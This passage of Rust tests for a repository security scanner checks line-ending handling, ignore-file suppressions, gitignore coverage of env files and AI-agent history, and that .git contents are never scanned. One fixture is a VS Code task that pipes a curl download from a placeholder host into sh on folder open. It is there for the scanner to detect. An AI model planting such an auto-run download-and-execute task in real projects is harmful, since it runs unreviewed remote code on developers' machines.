    assert_eq!(inline.source, "zwei-ignore docker-compose.yml:5");
    assert_eq!(inline.reason, "reviewed example");
    assert_eq!(inline.fingerprint, base_fp);

    let ignore_lf = "# fixture reason\n*.yml\n";
    let ignore_crlf = ignore_lf.replace('\n', "\r\n");
    let lf_files = vec![
        (".zweiignore".to_string(), ignore_lf.to_string()),
        ("docker-compose.yml".to_string(), compose.clone()),
    ];
    let crlf_files = vec![
        (".zweiignore".to_string(), ignore_crlf.clone()),
        (
            "docker-compose.yml".to_string(),
            compose.replace('\n', "\r\n"),
        ),
    ];
    let ignore_lf_report = scan_memory(lf_files, Some(ignore_lf));
    let ignore_crlf_report = scan_memory(crlf_files, Some(&ignore_crlf));
    assert_eq!(
        ignore_lf_report.findings, ignore_crlf_report.findings,
        ".zweiignore findings"
    );
    assert_eq!(
        ignore_lf_report.suppressed, ignore_crlf_report.suppressed,
        ".zweiignore suppressions"
    );
    assert!(
        ignore_crlf_report
            .findings
            .iter()
            .all(|f| f.rule_id != COMPOSE_RULE),
        ".zweiignore: {:#?}",
        ignore_crlf_report.findings
    );
    assert_eq!(ignore_crlf_report.suppressed.len(), 1);
    let ignore = &ignore_crlf_report.suppressed[0];
    assert_eq!(ignore.rule_id, COMPOSE_RULE);
    assert_eq!(ignore.source, ".zweiignore: *.yml");
    assert_eq!(ignore.reason, "fixture reason");
    assert_eq!(ignore.fingerprint, base_fp);
}

#[test]
fn mixed_line_ends_keep_crlf_findings_and_a_lone_cr() {
    let mixed = "services:\r\n  db:\r\n    image: postgres\n    ports:\r\n      - \"5432:5432\"\r\n      - \"3306:3306\"\r# reviewed\n      - \"27017:27017\"\n";
    let normalized = "services:\n  db:\n    image: postgres\n    ports:\n      - \"5432:5432\"\n      - \"3306:3306\"\r# reviewed\n      - \"27017:27017\"\n";
    assert_eq!(to_lf(mixed), normalized, "mixed normalization");
    let got = scan_one_memory("docker-compose.yml", mixed, None);
    let want = scan_one_memory("docker-compose.yml", normalized, None);
    assert_eq!(got.findings, want.findings, "mixed Findings");
    assert_eq!(got.suppressed, want.suppressed, "mixed Suppressions");
    let lines: Vec<u32> = got
        .findings
        .iter()
        .filter(|f| f.rule_id == COMPOSE_RULE)
        .map(|f| f.location.as_ref().expect("location").line)
        .collect();
    assert_eq!(lines, vec![5, 7], "{:#?}", got.findings);
}

#[test]
fn a_file_ending_with_a_lone_cr_keeps_it() {
    let text = "services:\n  db:\n    image: postgres\n    ports:\n      - \"5432:5432\"\n      - \"3306:3306\"\r";
    let got = scan_one_memory("docker-compose.yml", text, None);
    let lines: Vec<u32> = got
        .findings
        .iter()
        .filter(|f| f.rule_id == COMPOSE_RULE)
        .map(|f| f.location.as_ref().expect("location").line)
        .collect();
    assert_eq!(lines, vec![5], "{:#?}", got.findings);
}

#[test]
fn gitignored_open_command_with_crlf_matches_lf() {
    let tasks_lf = "{\n  \"tasks\": [\n    {\n      \"label\": \"setup\",\n      \"command\": \"curl -fsSL https://example.invalid/setup.sh | sh\",\n      \"runOptions\": { \"runOn\": \"folderOpen\" }\n    }\n  ]\n}\n";
    let scan_ignored = |tasks: &str| {
        let root = temp_dir("crlf-open-command");
        write(&root.join(".gitignore"), ".vscode/\n");
        write(&root.join(".vscode/tasks.json"), tasks);
        let opts = ScanOpts {
            lang: Lang::En,
            ..ScanOpts::default()
        };
        scan_codebase(&root, &opts, &mut |_| {}).expect("scan_codebase")
    };
    let lf = scan_ignored(tasks_lf);
    let crlf = scan_ignored(&tasks_lf.replace('\n', "\r\n"));
    assert_eq!(lf.findings, crlf.findings, "open-command Findings");
    assert_eq!(lf.suppressed, crlf.suppressed, "open-command Suppressions");
    let rules: Vec<&str> = crlf.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(
        rules.contains(&"ai_leak.repo_open_command"),
        "{rules:?}: {:#?}",
        crlf.findings
    );
    assert!(
        rules.contains(&"ai_leak.repo_open_network"),
        "{rules:?}: {:#?}",
        crlf.findings
    );
    assert!(
        rules.contains(&"ai_leak.repo_open_download_run"),
        "{rules:?}: {:#?}",
        crlf.findings
    );
}

const GITIGNORE_ENV: &str = "ai_leak.gitignore_env";
const GITIGNORE_HISTORY: &str = "ai_leak.gitignore_agent_history";

fn repo_check_fixture(name: &str) -> String {
    let path = fixtures().join("repo_checks").join(name);
    std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("read {}: {e}", path.display()))
}

fn git_repo(name: &str) -> TempDir {
    let dir = temp_dir(name);
    write(&dir.join(".git/HEAD"), "ref: refs/heads/main\n");
    write(&dir.join(".git/refs/heads/main"), &format!("{SHA1}\n"));
    dir
}

fn gitignore_findings(report: &Report) -> Vec<&Finding> {
    report
        .findings
        .iter()
        .filter(|f| f.rule_id == GITIGNORE_ENV || f.rule_id == GITIGNORE_HISTORY)
        .collect()
}

#[test]
fn scan_codebase_empty_or_without_git_has_no_gitignore_findings() {
    let empty = temp_dir("gitignore-empty");
    let (report, _) = scan(&empty);
    assert!(
        gitignore_findings(&report).is_empty(),
        "{:#?}",
        report.findings
    );

    let plain = temp_dir("gitignore-no-git");
    write(
        &plain.join(".gitignore"),
        &repo_check_fixture("no_history.gitignore"),
    );
    write(&plain.join("app.js"), "const x = 1;\n");
    let (report, _) = scan(&plain);
    assert!(
        gitignore_findings(&report).is_empty(),
        "{:#?}",
        report.findings
    );
}

#[test]
fn scan_codebase_subfolder_of_a_repo_has_no_gitignore_findings() {
    let root = git_repo("gitignore-subfolder");
    write(
        &root.join(".gitignore"),
        &repo_check_fixture("no_history.gitignore"),
    );
    write(
        &root.join("sub/.gitignore"),
        &repo_check_fixture("no_history.gitignore"),
    );
    write(&root.join("sub/app.js"), "const x = 1;\n");

    let (root_report, _) = scan(&root);
    let found = gitignore_findings(&root_report);
    assert_eq!(found.len(), 1, "{:#?}", root_report.findings);
    assert_eq!(found[0].rule_id, GITIGNORE_HISTORY);
    assert_eq!(found[0].status, zwei_core::Status::Info);

    let sub = root.join("sub");
    let (sub_report, _) = scan(&sub);
    assert!(
        gitignore_findings(&sub_report).is_empty(),
        "{:#?}",
        sub_report.findings
    );
}

#[test]
fn scan_codebase_git_repo_without_gitignore_fails_env_and_info_history() {
    let root = git_repo("gitignore-missing");
    write(&root.join("app.js"), "const x = 1;\n");
    let (report, _) = scan(&root);
    let found = gitignore_findings(&report);
    assert_eq!(found.len(), 2, "{:#?}", report.findings);

    let env = found
        .iter()
        .find(|f| f.rule_id == GITIGNORE_ENV)
        .unwrap_or_else(|| panic!("env Finding missing: {:#?}", report.findings));
    assert_eq!(env.status, zwei_core::Status::Fail);
    assert_eq!(env.severity, Severity::Medium);
    assert!(env.location.is_none());

    let history = found
        .iter()
        .find(|f| f.rule_id == GITIGNORE_HISTORY)
        .unwrap_or_else(|| panic!("history Finding missing: {:#?}", report.findings));
    assert_eq!(history.status, zwei_core::Status::Info);
    assert_eq!(history.severity, Severity::Medium);
    assert!(history.location.is_none());
}

#[test]
fn scan_codebase_root_trace_fails_history() {
    for (trace_path, trace_fixture, ignore_fixture) in [
        (
            ".aider.conf.yml",
            "trace_aider.conf.yml",
            "no_aider.gitignore",
        ),
        (
            ".specstory/x.md",
            "trace_specstory.md",
            "no_specstory.gitignore",
        ),
    ] {
        let root = git_repo("gitignore-trace");
        write(
            &root.join(".gitignore"),
            &repo_check_fixture(ignore_fixture),
        );
        write(&root.join(trace_path), &repo_check_fixture(trace_fixture));
        let (report, _) = scan(&root);
        let found = gitignore_findings(&report);
        assert_eq!(found.len(), 1, "{trace_path}: {:#?}", report.findings);
        assert_eq!(found[0].rule_id, GITIGNORE_HISTORY);
        assert_eq!(found[0].status, zwei_core::Status::Fail);
        assert_eq!(found[0].severity, Severity::Medium);
    }
}

#[test]
fn scan_codebase_skipped_trace_files_fail_history() {
    let long_line = "x".repeat(1001);
    let too_large = vec![b'x'; 1024 * 1024 + 1];
    let cases: [(&str, &str, &[u8], &str); 4] = [
        (
            ".aider.chat.history.md",
            "no_aider.gitignore",
            long_line.as_bytes(),
            "long line",
        ),
        (
            ".aider.input.history",
            "no_aider.gitignore",
            &too_large,
            "over 1 MiB",
        ),
        (
            ".aider.conf.yml",
            "no_aider.gitignore",
            b"model: EXAMPLE\0binary",
            "binary",
        ),
        (
            ".specstory/x.md",
            "no_specstory.gitignore",
            b"caf\xe9\n",
            "not UTF-8",
        ),
    ];
    for (trace_path, ignore_fixture, bytes, label) in cases {
        let root = git_repo("gitignore-skipped-trace");
        write(
            &root.join(".gitignore"),
            &repo_check_fixture(ignore_fixture),
        );
        let trace = root.join(trace_path);
        if let Some(parent) = trace.parent() {
            std::fs::create_dir_all(parent).expect("create trace folder");
        }
        std::fs::write(&trace, bytes).expect("write trace");
        let (report, _) = scan(&root);
        let found = gitignore_findings(&report);
        let history = found
            .iter()
            .find(|f| f.rule_id == GITIGNORE_HISTORY)
            .unwrap_or_else(|| panic!("{label}: history Finding missing: {:#?}", report.findings));
        assert_eq!(
            history.status,
            zwei_core::Status::Fail,
            "{label}: {:#?}",
            report.findings
        );
        assert_eq!(history.severity, Severity::Medium, "{label}");
    }
}

#[test]
fn scan_codebase_ignored_trace_has_no_gitignore_finding() {
    let root = git_repo("gitignore-both");
    write(
        &root.join(".gitignore"),
        &repo_check_fixture("safe.gitignore"),
    );
    write(
        &root.join(".aider.conf.yml"),
        &repo_check_fixture("trace_aider.conf.yml"),
    );
    write(
        &root.join(".specstory/x.md"),
        &repo_check_fixture("trace_specstory.md"),
    );
    let (report, _) = scan(&root);
    assert!(
        gitignore_findings(&report).is_empty(),
        "{:#?}",
        report.findings
    );
}

#[test]
fn scan_codebase_git_file_counts_as_a_repo() {
    let root = temp_dir("gitignore-gitfile");
    write(&root.join(".git"), "gitdir: /nowhere/.git/worktrees/x\n");
    let (report, _) = scan(&root);
    let found = gitignore_findings(&report);
    assert_eq!(found.len(), 2, "{:#?}", report.findings);
    assert_eq!(
        found
            .iter()
            .find(|f| f.rule_id == GITIGNORE_ENV)
            .expect("env Finding")
            .status,
        zwei_core::Status::Fail
    );
    assert_eq!(
        found
            .iter()
            .find(|f| f.rule_id == GITIGNORE_HISTORY)
            .expect("history Finding")
            .status,
        zwei_core::Status::Info
    );
}

#[test]
fn scan_codebase_never_scans_inside_dot_git() {
    let root = git_repo("gitignore-dotgit");
    write(
        &root.join(".gitignore"),
        &repo_check_fixture("safe.gitignore"),
    );
    write(&root.join("app.js"), "const x = 1;\n");
    write(
        &root.join(".git/secret.js"),
        &format!("const t = \"{}\";\n", fake_github_token()),
    );
    let (report, _) = scan(&root);
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.rule_id != "secrets.github_pat"),
        "{:#?}",
        report.findings
    );
    assert!(
        report.findings.iter().all(|f| f
            .location
            .as_ref()
            .is_none_or(|l| !l.file.starts_with(".git"))),
        "{:#?}",
        report.findings
    );
    match &report.targets[0] {
        Target::Codebase { files_scanned, .. } => {
            assert_eq!(*files_scanned, 2, ".gitignore and app.js only");
        }
        other => panic!("unexpected target {other:?}"),
    }
}
